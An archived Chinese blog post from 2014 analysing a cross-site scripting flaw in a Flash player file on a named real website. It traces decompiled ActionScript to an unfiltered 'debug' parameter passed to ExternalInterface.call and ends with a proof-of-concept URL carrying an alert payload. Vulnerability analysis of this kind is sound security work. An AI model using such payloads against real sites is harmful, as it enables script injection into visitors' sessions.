---
title: 简单分析个 flash xss
author: Chu
blog_name: Chu's BLoG
blog_url: https://sh3ll.me/
source_url: https://sh3ll.me/posts/a-flash-xss
published_at: '2014-03-13'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Chu
- 网络安全
- 编程开发
summary: Chu 的博客
license: 版权归原作者所有
content_hash: sha256:fac7be211e6deb0eaf0c866fbfdf2303cb4652b9bf98675e7acda0754c5a0356
---

> **原文标题**：简单分析个 flash xss
> **作者 / 博客**：Chu（[Chu's BLoG](https://sh3ll.me/)）
> **原文链接**：<https://sh3ll.me/posts/a-flash-xss>
> **发布日期**：2014-03-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布时间: 2014-03-13 20:18
更新时间: 2014-03-13 20:18

url: <http://yximg.mop.com/minisite/201007/baodaopage/Scripts/player.swf>

wget 下来，反编译，看到是 as3 的，搜索 loaderinfo，发现:

```javascript
public function loadConfig():void{
    this.loadCookies();
    if (this.xmlConfig){
        this.loadXML(this.xmlConfig);
    } else {
        this.loadFlashvars(RootReference.root.loaderInfo.parameters);
    };
}
```

可以看到 loaderinfo.parameters 被带入了 loadFlashvars，搜索这个函数，看看它是怎么定义的：

```javascript
public function loadFlashvars(_arg1:Object):void{
    var param: = null;
    var params: = _arg1;
    try {
        for (param in params) {
            this.setConfigParam(param, params[param]);
        };
        dispatchEvent(new Event(Event.COMPLETE));
    } catch(e:Error) {
        dispatchEvent(new ErrorEvent(ErrorEvent.ERROR, false, false, e.message));
    };
}
```

看到这句 `this.setConfigParam(param, params[param]);`，然后跟踪 `setConfigParam`：

```javascript
private function setConfigParam(_arg1:String, _arg2:String):void{
    this._config[_arg1.toLowerCase()] = Strings.serialize(Strings.decode(_arg2));
}
```

这里可以看到参数被传到了 `config` 中，然后我们再看对 `config` 进行了那些调用，搜索 `_config`：

```javascript
private static function send(_arg1:String):void{
    var _local2:String = (_config) ? _config.debug : TRACE;
    switch (_local2){
        case ARTHROPOD:
            CONNECTION.send(CONNECTION_NAME, “debug”, “CDC309AF”, _arg1, 0xCCCCCC);
            break;
        case CONSOLE:
            if (ExternalInterface.available){
                ExternalInterface.call(“console.log”, _arg1);
            };
            break;
        case TRACE:
            trace(_arg1);
            break;
        case NONE:
            break;
        default:
            if (ExternalInterface.available){
                ExternalInterface.call(_config.debug, _arg1);
            };
    };
}
```

此时已经明了，`debug` 参数未经过滤最后被 `ExternalInterface.call` 调用了，于是我们构造如下：

```
http://yximg.mop.com/minisite/201007/baodaopage/Scripts/player.swf?debug=alert(/ hello,world/));}catch(e){};//
```
